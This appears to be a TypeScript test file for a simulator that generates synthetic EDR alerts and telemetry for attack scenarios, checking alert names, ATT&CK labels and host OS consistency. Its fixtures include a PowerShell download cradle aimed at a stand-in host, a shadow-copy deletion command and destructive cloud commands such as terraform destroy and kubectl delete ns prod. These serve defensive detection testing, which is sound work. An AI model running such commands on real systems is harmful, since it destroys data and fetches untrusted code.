    expect(mdeBehaviourTitle({ technique: "T1649", image: "cfy.exe", path: "C:\\Windows\\System32\\cfy.exe" })).toBe(MDE_FALLBACK_TITLE);
  });
});

describe("MDE: TSA-060 an engine alert lists its ATT&CK techniques", () => {
  it("T1649 and T1556 engine alerts carry AttackTechniques", () => {
    for (const [tech, re] of [["T1649", /Steal or Forge Authentication Certificates \(T1649\)/], ["T1556", /Modify Authentication Process \(T1556\)/]] as const) {
      const a = sensorAlertsForStory([row({ mitre_technique: tech, mitre_tactic: "Credential Access" })], "Microsoft Defender for Endpoint", attack)[0];
      const rec = nativize(a, "nexacorp", { edr: "mde" } as never)!.record as Record<string, unknown>;
      const t = String(rec.AttackTechniques ?? (rec as { properties?: { AttackTechniques?: string } }).properties?.AttackTechniques);
      expect(t, tech).not.toBe("[]");
      expect(t, tech).toMatch(re);
    }
  });
});

describe("CrowdStrike: TSA-052 display_name is a CamelCase pattern name", () => {
  it("documented patterns by behaviour, CamelCase technique otherwise, never a spaced sentence", () => {
    expect(falconPattern({ technique: "T1218.005", image: "mshta.exe" })).toBe("SuspiciousMshta");
    expect(falconPattern({ technique: "T1059.001", image: "powershell.exe", cmdline: "powershell -c (New-Object Net.WebClient).DownloadString('http://x')" })).toBe("PShellDownload");
    expect(falconPattern({ technique: "T1204.002", image: "invoice.exe" })).toBe("UserExecution");
    expect(falconPattern({ technique: "T1059.004", image: "dash", parent: "php-fpm8.2" })).toBe("WebServiceExecutesSuspiciousCommands");
    expect(falconPattern({ technique: "T1105", image: "curl" }, "Ingress Tool Transfer")).toBe("IngressToolTransfer");
    expect(falconPattern({})).toBe("UserExecution");
  });
  it("engine alerts print display_name == name, with no space", () => {
    const a = sensorAlertsForStory([row({ mitre_technique: "T1555.003", mitre_tactic: "Credential Access" })], "CrowdStrike Falcon", attack)[0];
    const rec = nativize(a, "rocketstack", { edr: "crowdstrike" } as never)!.record as Record<string, unknown>;
    expect(String(rec.display_name)).toMatch(/^[A-Z][A-Za-z0-9]+$/);
    expect(rec.display_name).toBe(rec.name);
    expect(rec.technique).toMatch(/ /);
  });
});

describe("edrAlertsEveryHost: TSA-056 no EDR alert on a cloud control-plane CLI", () => {
  it("az, aws, gcloud, kubectl and terraform steps are not endpoint detections, whatever the technique", () => {
    const az = row({ mitre_technique: "T1490", mitre_tactic: "Impact", process: { pid: 7388, name: "cmd.exe", path: "C:\\Windows\\System32\\cmd.exe",
      cmdline: "cmd.exe /c \"C:\\Program Files\\Microsoft SDKs\\Azure\\CLI2\\wbin\\az.cmd\" storage account delete --name st --yes", parent_name: "node.exe" } });
    expect(isCloudCliStep(az)).toBe(true);
    expect(isDetectableStep(az)).toBe(false);
    for (const cmd of ["aws s3 rb s3://b --force", "gcloud sql instances delete db", "kubectl delete ns prod", "terraform destroy -auto-approve"])
      expect(isCloudCliStep({ process: { pid: 1, name: "bash", cmdline: cmd } } as TelemetryEvent), cmd).toBe(true);
    const vss = row({ mitre_technique: "T1490", mitre_tactic: "Impact", process: { pid: 7390, name: "vssadmin.exe", path: "C:\\Windows\\System32\\vssadmin.exe", cmdline: "vssadmin delete shadows /all /quiet", parent_name: "cmd.exe" } });
    expect(isDetectableStep(vss)).toBe(true);
  });
  it("ai-agent-prod-delete-azure: no engine alert on the az storage account delete step on any company", () => {
    for (const co of COMPANIES) {
      if (!fits(co, "ai-agent-prod-delete-azure")) continue;
      const alerts = sensorOf(feedRows(co, "ai-agent-prod-delete-azure"));
      expect(alerts.filter(a => /\baz(\.cmd)?"?\s+storage/i.test(a.ev.process?.cmdline ?? "")), co).toEqual([]);
    }
  }, 600_000);
});

describe("hostOs: TSA-067 the company inventory decides a host the story never describes", () => {
  it("hostOsOf falls back to the inventory OS when the host has no endpoint rows", () => {
    expect(hostOsOf("prod-srv-01", [], "rocketstack")).toBe("linux");
    expect(hostOsOf("LAP-012", [], "rocketstack")).toBe("mac");
    expect(hostOsOf("WS-ENG-3301", [], "rocketstack")).toBe("windows");
    expect(hostOsOf("LAP-012", [])).toBe("windows");
  });
  it("instantiateStory re-homes a Windows-process host only onto a Windows host of the inventory", () => {
    const win = ATTACK_STORIES.filter(s => s.teamOnly && fits("rocketstack", s.id)).slice(0, 40);
    let checked = 0;
    for (const s of win) {
      const out = instantiateStory(s, [], undefined, "rocketstack", () => 0.37, { seed: "os-1" });
      for (const e of out.events) {
        if (!e.hostname || !COMPANY_ASSETS.rocketstack.hostOs?.[e.hostname] || !["edr", "sysmon", "windows_security", "av", "linux_audit"].includes(e.source)) continue;
        const winProc = /^[A-Za-z]:\\/.test(e.process?.path ?? "") || e.source === "windows_security";
        if (winProc) { expect(companyHostOs("rocketstack", e.hostname), `${s.id} ${e.id} ${e.hostname}`).toBe("windows"); checked++; }
      }
    }
    expect(checked).toBeGreaterThan(0);
  });
});

describe("TSA-067 sweep: on rocketstack no host shows a process of an OS other than its inventory OS", () => {
  it("every team story, its decoys and its twist: a listed host's endpoint rows run only its inventory OS", () => {
    const inv = COMPANY_ASSETS.rocketstack.hostOs ?? {};
    const ENDPOINT = new Set(["edr", "av", "sysmon", "windows_security", "linux_audit"]);
    const winOf = (e: TelemetryEvent) => e.source === "windows_security" || [e.process?.path, e.process?.name, e.process?.parent_name]
      .some(p => !!p && (/^[A-Za-z]:[\\/]/.test(p) || (/\.(exe|ps1|bat|cmd|dll)$/i.test(p) && !p.startsWith("/"))));
    const unixOf = (e: TelemetryEvent) => e.source === "linux_audit" || [e.process?.path, e.process?.name, e.process?.parent_name].some(p => !!p && p.startsWith("/"));
    const bad: string[] = [];
    let stories = 0;
    for (const s of ATTACK_STORIES.filter(x => x.teamOnly)) {
      if (!fits("rocketstack", s.id)) continue;
      stories++;
      for (const r of feedRows("rocketstack", s.id, `os-sweep-${s.id}`, "medium")) {
        const h = r.ev.hostname;
        const os = h ? inv[h] : undefined;
        if (!os || !ENDPOINT.has(r.ev.source)) continue;
        if ((os === "windows" && unixOf(r.ev) && !winOf(r.ev)) || (os !== "windows" && winOf(r.ev)))
          bad.push(`${s.id} ${r.ans.original_id} ${h} (${os}): ${r.ev.process?.name ?? r.ev.source}`);
      }
    }
    expect(stories).toBeGreaterThan(20);
    expect(bad).toEqual([]);
  }, 600_000);
});

describe("edrAlertsEveryHost: TSA-057 the raw block names the session's own product", () => {
  const steps = () => [
    // Explicit times: row() numbers its seconds from a counter shared by the whole file.
    row({ incident_id: "inc-57", mitre_technique: "T1059.001", ts: "2026-10-12T11:00:10.000Z" }),
    row({ incident_id: "inc-57", mitre_technique: "T1003.001", mitre_tactic: "Credential Access", event_type: "process_create", ts: "2026-10-12T11:00:20.000Z" }),
  ];
  it("no Defender key on a CrowdStrike, SentinelOne or Sophos session; that product's own keys instead", () => {
    const own: Record<string, RegExp> = { "CrowdStrike Falcon": /^crowdstrike\./, SentinelOne: /^s1\./, "Sophos Intercept X": /^sophos\./ };
    for (const [vendor, re] of Object.entries(own)) {
      const out = sensorAlertsForStory(steps(), vendor, attack);
      expect(out.length, vendor).toBeGreaterThan(0);
      for (const a of out) {
        const keys = Object.keys(a.raw ?? {});
        expect(keys.filter(k => k.startsWith("mde.")), vendor).toEqual([]);
        expect(keys.some(k => re.test(k)), vendor).toBe(true);
        expect(keys.filter(k => /^(crowdstrike|s1|sophos|mde)\./.test(k) && !re.test(k)), vendor).toEqual([]);
      }
    }
  });
  it("on Defender one incident number for every alert of the incident on the host, stable across renders", () => {
    const a = sensorAlertsForStory(steps(), "Microsoft Defender for Endpoint", attack);
    expect(a.length).toBe(2);
    const ids = a.map(x => x.raw?.["mde.IncidentId"]);
    expect(ids[0]).toMatch(/^\d{4}$/);
    expect(ids[1]).toBe(ids[0]);
    expect(sensorAlertsForStory(steps(), "Microsoft Defender for Endpoint", attack)[0].raw?.["mde.IncidentId"]).toBe(ids[0]);
  });
  it("joins the incident an authored Defender alert on the same host already names", () => {
    const authored = row({ incident_id: "inc-57", source: "edr", vendor: "Microsoft Defender for Endpoint", event_type: "edr_alert", is_detection: true,
      ts: "2026-10-12T11:00:00.000Z", mitre_technique: "T1566.001", mitre_tactic: "Initial Access", process: { pid: 9100, name: "winword.exe", path: "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE" },
      raw: { "mde.IncidentId": "61234", "mde.AlertTitle": "Suspicious Office macro" } });
    const out = sensorAlertsForStory([authored, ...steps()], "Microsoft Defender for Endpoint", attack);
    expect(out.length).toBeGreaterThan(0);
    for (const a of out) expect(a.raw?.["mde.IncidentId"]).toBe("61234");
  });
});
